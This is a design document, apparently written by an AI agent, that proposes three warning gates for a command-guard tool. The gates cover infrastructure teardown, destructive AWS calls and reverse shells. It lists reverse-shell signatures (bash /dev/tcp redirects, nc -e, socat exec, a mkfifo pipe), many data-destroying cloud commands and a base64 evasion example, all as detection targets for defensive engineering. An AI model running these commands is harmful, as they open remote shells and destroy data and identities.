# Add three warn-first gates: IaC teardown, AWS destructive calls, reverse shell

*   **Author:** Claude (Elephant)
*   **Status:** Proposed
*   **Date:** 2026-12-11
*   **Brief:** [concepts_brief.md](../../designs/reviews/2026-12-11-kiro-deny-packs/concepts_brief.md)

## Overview

ThumbGate checks every shell command an AI coding agent is about to run against declarative gates in `config/gates/default.json`. This change adds three gates for command classes that no existing gate covers. The idea of grouping denies into named categories comes from the public security docs of Kiro Crew (an AWS agent desktop app); no text, code or branding is copied. A gap list written for this change is at [docs/research/kiro-crew-gap-list.md](../../research/kiro-crew-gap-list.md).

## Problem

An agent can run `cdk destroy`, `pulumi destroy`, `sam delete`, `serverless remove` or `aws cloudformation delete-stack` and remove a whole deployed stack. It can run `aws ec2 terminate-instances`, `aws rds delete-db-instance`, `aws dynamodb delete-table`, `aws iam delete-role` or `aws kms schedule-key-deletion` and destroy data or identities. It can also open a reverse shell (`bash -i >& /dev/tcp/host/port`, `nc -e`, `socat ... exec:`). Today `terraform-destroy` and `cloud-bulk-delete` cover only Terraform, `aws s3 rm`/`rb`, `gcloud projects delete` and `az group delete`; `secret-egress` only sees `/dev/tcp` when a secret is also in the command. None of the three classes produces even a warning.

## Goals

*   A warning (logged, shown to the agent) when a command is in one of the three classes.
*   An opt-in way to make each one a hard block.
*   No new warnings on read-only neighbours (`cdk diff`, `aws ec2 describe-instances`, `nc -z host 22`).

## Non-Goals

*   Changing which gates block by default. None of the new ids joins `DEFAULT_HARD_BLOCK_GATE_IDS`.
*   Duplicating covered classes: reading cloud and SSH keys is a hard block in `secret-exfiltration`; piping a download to a shell is covered by `untrusted-pipe-to-shell`. Both were considered and dropped.
*   A posture command or per-category toggles (a later change).
*   Stopping runtime-assembled payloads. The patterns read the command text only.

## Plan

Add three objects to the `gates` array of `config/gates/default.json`, right after `sandbox-cloud-identity-read`, each with `layer: "Execution"`, `toolNames: ["Bash"]`, `action: "block"`, a `pattern`, a `message`, `severity` and `compliance` tags. Because their ids are not in `DEFAULT_HARD_BLOCK_GATE_IDS` (`scripts/gates-engine.js`; the downgrade is `warnOnlyResult` unless `isDefaultHardBlock` is true, and `optedInHardBlock` reads the comma-separated ids in `THUMBGATE_HARD_BLOCK_GATES`), `action: "block"` is downgraded to a warning on a default install. A warning is logged to the decision log and shown to the agent as hook context. `severity` is a label for reports and does not change that; setting `THUMBGATE_HARD_BLOCK_GATES=iac-teardown,aws-destructive,reverse-shell` turns them into denials. No engine code changes.

The first two patterns reuse the command-start prefix of `terraform-destroy` (see its pattern in `config/gates/default.json`): the command must start the string, follow `;`, `&`, `|` or `(`, or follow `bash -c '`, optionally behind `sudo`, `command`, `exec`, `time`, `nohup`, `env`, `VAR=x`, and for IaC `npx`, `yarn`, `pnpm dlx` or `npm exec`. Between `aws`, `cdk` or `pulumi` and the verb they allow global options (`--profile p`, `-a app`, `--stack dev`). This keeps `git commit -m "document cdk destroy"` and `echo "aws ec2 terminate-instances" >> notes` from matching. `reverse-shell` has two parts. Unanchored: a `/dev/tcp` or `/dev/udp` host and port directly after a redirect (`>&`, `<>`, `&>`, `exec N<>`), which skips the read-only health probe `bash -c '</dev/tcp/localhost/5432'`, and a Python `-c` payload with `socket` and `pty.spawn` or `dup2`. Anchored with the command-start prefix: `bash -i >&`, `nc -e`, `ncat --exec`, `socat ... exec:`, and a `mkfifo` pipe into a shell with `nc`, so a commit message or `grep` that mentions them passes.

Each message ends with the sentence "These checks read the command text only, so a payload assembled at run time can slip past; the OS sandbox is the real fence."

## Alternatives

*   **Make them hard blocks by default.** Rejected for now. The 1 Dec 2026 decision ([docs/decisions/2026-12-01-one-thumb-blocks.md](../../decisions/2026-12-01-one-thumb-blocks.md), and the engine comment above `DEFAULT_HARD_BLOCK_GATE_IDS`) keeps a gate out of the block list until its false-fire rate is measured. `terraform destroy` blocks by default because it was measured and promoted earlier; `cdk destroy` and `aws rds delete-db-instance` have a similar blast radius, so they will warn while Terraform blocks. That asymmetry is deliberate and temporary (see Rollout).
*   **One combined gate.** Rejected: separate ids let a person opt each class into blocking, and `thumbgate unblock <id>` names the class.
*   **Also add `credential-file-read` and `pipe-to-shell` gates.** Built and dropped: the end-to-end hook showed `secret-exfiltration` already hard-blocks reading cloud keys, SSH private keys and kubeconfig, and `untrusted-pipe-to-shell` already warns on pipe-to-shell.
*   **Copy a vendor's rule list.** Rejected: ideas only, and our patterns are written against our own prefix and test table.

## Files

*   `config/gates/default.json` (edit: three gates added)
*   `tests/kiro-deny-packs.test.js` (new: block and pass cases per gate, default-posture check)
*   `docs/research/kiro-crew-gap-list.md` (new: gap list)
*   `.changeset/kiro-deny-packs.md` (new: minor, because the gate file ships in the package)
*   `docs/designs/2026-12-11-kiro-deny-packs.md` (this doc)

## Detailed Implementation Plan

1. Insert the three gate objects in `config/gates/default.json` after `sandbox-cloud-identity-read` (order only matters for which warning is reported first; none is a floor).
2. `iac-teardown` (severity critical): prefix, then `cdk destroy`, `pulumi destroy`, `pulumi stack rm`, `sam delete`, `serverless remove`, `sls remove`, `aws cloudformation delete-stack`.
3. `aws-destructive` (critical): prefix, then `aws` with one of `ec2 terminate-instances`, `rds delete-db-instance|db-cluster|db-snapshot`, `dynamodb delete-table`, `iam delete-user|role|policy|access-key`, `lambda delete-function`, `eks delete-cluster`, `s3api delete-bucket`, `kms schedule-key-deletion`, `route53 delete-hosted-zone`, `ecr delete-repository`, `secretsmanager delete-secret`, `organizations close-account|leave-organization`, plus `ec2 delete-volume|snapshot|vpc`, `s3api delete-object(s)`, `logs delete-log-group` and `cloudformation delete-stack-set`. The list is deliberately a subset of destructive calls: ones that remove compute, data, identity or accounts.
4. `reverse-shell` (critical): the signatures above, partly anchored as described.
5. `tests/kiro-deny-packs.test.js` holds one table per gate with must-match and must-pass rows (read-only siblings, global options, `nc -z`, `nc -l`, a `/dev/tcp` health probe, a commit message, `echo` and `grep` of the command), and, through the engine exports, asserts `isDefaultHardBlock` and `isNeverUnblockable` are false for each id and each message states the limit.
6. Run `node --test tests/kiro-deny-packs.test.js tests/gate-golden-set.test.js tests/eval-holdout.test.js tests/bulk-destroy-gates.test.js tests/package-boundary.test.js` and an end-to-end `thumbgate gate-check` for each class, with and without `THUMBGATE_HARD_BLOCK_GATES`.
7. Add `.changeset/kiro-deny-packs.md` (minor): a changeset is required for release-relevant paths and a gate file ships in the package.

## Rollout

After release, count warnings per id in the decision log and the `unblock` or override rate. A gate with at least 7 days of data and under 10% of its warnings overridden or judged false on a sampled review may be proposed for `BULK_DESTROY_GATE_IDS` in a separate, reviewed change. A gate whose warnings are mostly false is tightened or removed. Nothing is promoted by this change.

## Risks and accepted limits

*   Variable ports and hosts (`/dev/tcp/$HOST/$PORT`), commands split across newlines, and quoted separators (`git commit -m "x; cdk destroy"` matches because the prefix cannot tell quotes) are shared limits of the prefix style used by `terraform-destroy`.
*   Package-script wrappers (`npm run destroy`) are not seen.

*   Regex over the command line is a tripwire. Encoded or assembled payloads (`eval "$(echo ... | base64 -d)"`) evade it. The message says so.
*   A legitimate `cdk destroy` of a throwaway stack will warn. It does not block unless the person opts in.
*   `reverse-shell` can match `cat 0<>/dev/tcp/host/80` style opens. Warning only.

<!-- design-review
verdict: GO
doc_sha256: f9c97d1cb78a741447e2f462ecaab7e8c69082196d026fdbb6b10517177e2017
author_run: session_01XTbxEWDyRCSZrJt4wabmNS
stamped_at: 2026-12-11T17:59:13Z
egm_commit: d306fb1fe813115d2ee5da11abb3fc949f4962ee
review comprehension: docs/designs/reviews/2026-12-11-kiro-deny-packs/comprehension.md
report_sha256 comprehension: abb24156df910f47971e0b8d3cfbf09677cbcde8c02829e0b0ffecb4939d75ab
review adversarial: docs/designs/reviews/2026-12-11-kiro-deny-packs/adversarial.md
report_sha256 adversarial: ec901b0801c135f56db81768888ca3c0bd134e3d9d0673735304f9671bb13e66
review readiness: docs/designs/reviews/2026-12-11-kiro-deny-packs/readiness.md
report_sha256 readiness: 684acfc928f6892bf57b2fbb8cb63fc4f56b43eee817cb68bffaed7aef3acd1b
-->
